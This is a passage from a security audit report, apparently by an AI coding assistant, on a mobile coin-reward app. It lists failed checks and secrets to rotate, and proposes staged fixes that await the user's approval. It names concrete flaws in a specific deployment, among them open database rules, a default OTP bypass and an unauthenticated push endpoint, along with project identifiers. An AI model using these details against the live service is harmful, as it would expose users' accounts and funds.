| **3. Network & Transport Security** | HTTPS, CORS, ATS, Android network config | **Failed** | `NSAllowsLocalNetworking=true`; missing Android `network_security_config.xml` (though merged `release` manifest has `usesCleartextTraffic="false"`); `quizService.js` fetches arbitrary RTDB URLs; Edge Function CORS `*`. |
| **4. Authentication & Session** | Auth, OTP, Admin, JWT, biometric, logout | **Failed** | Hardcoded client `ADMIN_OTP`; client-only `AdminPanel` gate; deterministic phone password (`derivePhoneAuthSecret`); default `"123456"` OTP bypass; unauthenticated `send-chat-push` (`--no-verify-jwt`). |
| **5. Storage & Local Data** | `EncryptedStorage`, `AsyncStorage`, backups | **Failed** | `allowBackup="false"` on Android (good), but `SecureAuthStorage` falls back to `AsyncStorage` on error, `USER_PROFILE` & `ADMIN_ACTIVE_SESSION` stored in plaintext `AsyncStorage`, PII logged in `console.log`. |
| **6. Backend & Firebase/Supabase** | RTDB rules, Supabase RLS, RPCs, Edge Functions | **Failed** | `database.rules.json` open `.read: true`/`.write: true`; client balance fallbacks bypass RPCs; `profiles`/`wallet_transactions` RLS missing from repo SQL (`NOT VERIFIED` live). |
| **7. Authorization, Logic & Money** | Coins, ads, quiz, games, withdrawals, race conditions | **Failed** | DB `reward_user_coins` accepts client calls up to 100 coins with no server rate-limit or ad/game proof; client fallbacks directly `UPDATE profiles.wallet_balance`; Admin financial actions write client-side to RTDB without server admin check. |
| **8. Mobile Attack Surface** | Exported components, deep links, IPC, inputs | **Partial / Passed** | `MainActivity` is the only exported component (`exported="true"`), receiver/provider exported flags default/false; no unsafe WebView JS bridges found. However `MainActivity` immediate update flow should be tested against bypass, and OTA fallback is hijackable. |
| **9. Code & Build Hygiene** | Hermes, ProGuard/R8, debug flags, error handling | **Partial / Failed** | Hermes & R8/minify + `shrinkResources` enabled on release, `ErrorBoundary` present, AAB includes `debugsymbols`. However `jest` test fails, `Stallion` dead code/native lib remains in AAB, and `security_scan.sh` misreports clean pass. |
| **10. iOS Platform Security** | ATS, Info.plist permissions, Pods/Keychain | **Failed / NOT VERIFIED** | `Info.plist` has leftover `StallionAppToken` and empty `NSLocationWhenInUseUsageDescription`. Xcode build / CocoaPods / `PrivacyInfo.xcprivacy` `NOT VERIFIED`. |
| **11. Privacy & Store Compliance** | Permissions, telemetry, Data Safety, deletion | **Failed** | Collects IP, GPS lat/long, device ID, phone, UPI without in-app Privacy Policy, Terms, or self-serve Account Deletion flow; `CAMERA`/`RECORD_AUDIO` permissions & Play Store HTML scraping present. |
| **12. AI / LLM / Prompt Risks** | Prompt injection, AI endpoints | **Passed (N/A)** | `CLIPDROP_API_KEY` exists in `.env` (`L1`) and is unused in `src/` (remove dead secret from `.env` cleanly). No LLM prompts/chatbots in app code. |
| **13. Error Handling & Logging** | Stack traces, PII logs, crash boundary | **Partial / Failed** | `ErrorBoundary` hides stack traces in UI cleanly, and some screens handle offline gracefully; however `console.log` prints user phone/email/auth errors in multiple files. |
| **14. Dynamic Runtime Tests** | Recommended checks for Phase 2 / Staging | **NOT VERIFIED** | Run live Firebase RTDB `curl` read/write probe after locking rules; test `send-chat-push` rejection without JWT; run Jest + ESLint + Android Release Gradle/AAB verification; test rooted/ADB backup & Play In-App Update flow. |

---

## 5. Manual External Actions Needed (Outside Codebase)

Because these live in external dashboards or git history, you should perform them personally:
1. **Rotate All Previously Committed & Bundled Secrets:**
   - Change `ADMIN_OTP` and rotate `SUPABASE_SERVICE_ROLE_KEY` / `HOT_UPDATER_SUPABASE_SERVICE_ROLE_KEY` (only keep service keys outside client `.env`).
   - Rotate/revoke `CLIPDROP_API_KEY` (from `.env:1`) and the exposed **Stallion** token (`StallionAppToken` `spb_…[REDACTED]` in `strings.xml` / `Info.plist`).
   - Request an **Upload Key Reset** in Google Play Console if `android/app/CoinVault.jks` from pre-`0d6bbea` git history was shared or stored on untrusted machines, and generate a new strong release keystore + passwords (never `123456`).
2. **Firebase Console (`facevaultapp-bb50e`):**
   - Publish locked `database.rules.json` rules immediately after Phase 2 fixes, and purge any leaked test/stale tokens or compromised `/app_config/adminSession` entries.
3. **Supabase Dashboard (`uwpnfnwqluxhzlnewcgp`):**
   - Verify and tighten RLS on `profiles`, `wallet_transactions`, `admin_user_data`, and `daily_bonuses` (disallow client `UPDATE` on `wallet_balance`, `role`, `is_admin`).
   - Disable unverified email/phone auto-confirmation bypasses, configure real SMS OTP provider (Twilio/MSG91) if keeping phone OTP, and require password reset / re-verification for accounts created via deterministic `derivePhoneAuthSecret`.
   - Enable JWT verification on Edge Functions once Phase 2 deploys updated `send-chat-push`.
4. **Google Play Console / App Store Connect:**
   - Publish a hosted **Privacy Policy** and **Account Deletion** web URL matching all telemetry/permissions (`IP`, `deviceId`, `phone`, `email`, `UPI`, AdMob ID), and update Play Data Safety declarations.
   - Generate & store your **HotUpdater RSA bundle signing private key** securely (outside git/client) before enabling signed OTA verification.

---

## 6. Overall Risk & Confidence

- **Overall Security Risk Rating:** **CRITICAL** (not safe for production / public Play Store financial payouts in its current state).
- **Why:** Unauthenticated Firebase RTDB read/write rules + deterministic phone-auth passwords + client-bundled `ADMIN_OTP` + unauthenticated `send-chat-push` + client balance/reward endpoints without server verification expose the entire user base, admin panel, OTA pipeline, and coin/withdrawal ledger to trivial remote exploitation.
- **Audit Confidence:** **High** on all static source, Android manifest/build, Edge Function scripts, and RTDB rule findings (`CONFIRMED` directly from repo files). **Moderate / Incomplete** on live Supabase table RLS policies (`profiles`, `wallet_transactions`, `admin_user_data`) and iOS native Xcode Pods build (`NOT VERIFIED` from repo alone).

---

## 7. Proposed Phase 2 Plan (Ordered Critical → Low, One Small Commit Each)

Upon your `"APPROVED"`, I propose executing the following isolated commits, verifying tests/builds/scans after each:

1. **Commit 1 (Critical — RTDB Lockdown):** Lock down `database.rules.json` so unauthenticated reads/writes on `/users`, `/wallets`, `/withdraw_requests`, `/chats`, `/app_config`, `/quizConfig`, `/marqueeMessages` are denied, and update `scripts/security_scan.sh` to enforce strict rule checks. *(Coordinate with Firebase Auth or Supabase Edge Function proxy for legitimate client ops.)*
2. **Commit 2 (Critical — Remove Client Admin Secrets & Auth Bypass):** Remove `ADMIN_OTP` / hardcoded admin credentials from client bundling (`adminConfig.js`, `.env` exposure via `@env`) and remove deterministic `derivePhoneAuthSecret` / `"123456"` bypass (`supabaseService.js`, `OTPScreen.jsx`); enforce server-verified authentication + Admin JWT role checks.
3. **Commit 3 (Critical — Secure `send-chat-push` Edge Function):** Require verified Supabase JWT (`verify_jwt` / `auth.getUser`) in `scripts/deploy_push_server.mjs`, enforce sender authorization (`userId === caller.id` or verified Admin), sanitize inputs, and tighten CORS/error details.
4. **Commit 4 (High — Server-Enforced Coin/Withdrawal/Admin Ledger & RLS SQL):** Remove client `profiles.wallet_balance` update fallbacks (`atomicRewardCoins`, `atomicProcessWithdrawal`), commit complete declarative RLS policies to `supabase_security_hardening.sql` (blocking client balance/role updates), add rate-limits / server checks on rewards, and route Admin financial/user actions through verified Admin server logic.
5. **Commit 5 (High — Signed OTA & Remove Unsafe RTDB OTA Fallback):** Configure HotUpdater asymmetric bundle signing, lock/remove writable client RTDB `/app_config/ota` fallback (`otaResolver.js`, `sync_ota_manifest.mjs`), and validate hashes/versions strictly.
6. **Commit 6 (High — Clean Git Tracking, Remove Stallion & Fix Android Signing Defaults):** Remove `dist/` and `android/app/release/*.{apk,aab}` from git tracking + update `.gitignore`, remove `"123456"` signing fallbacks in `android/app/build.gradle`, and remove leftover `react-native-stallion` / `stallion-cli` / `Stallion*` keys (`strings.xml`, `Info.plist`, `proguard-rules.pro`, `StallionUpdateModal.jsx`).
7. **Commit 7 (High — Dependencies & Jest Fix):** Upgrade vulnerable packages (`npm audit fix`, pin critical versions in `package.json`) and fix `jest.config.js` so `npm test` runs and passes cleanly with security regression unit tests.
8. **Commit 8 (Medium — Transport, Storage, Logging & Privacy/Policy Hardening):** Add Android `network_security_config.xml` + explicit `usesCleartextTraffic="false"` for release, validate `https://` in `quizService.js`, remove plaintext `AsyncStorage` fallback for auth tokens and encrypt `USER_PROFILE` / `ADMIN_ACTIVE_SESSION`, gate/mask PII `console.log`, remove unused `CAMERA`/`RECORD_AUDIO`/empty `NSLocationWhenInUseUsageDescription`, and add Privacy Policy / Terms / Self-Serve Account Deletion UI hooks.

---

**Reply `"APPROVED"` to begin Phase 2 (starting cleanly from Commit 1), or specify any adjustments/constraints to the plan first.**
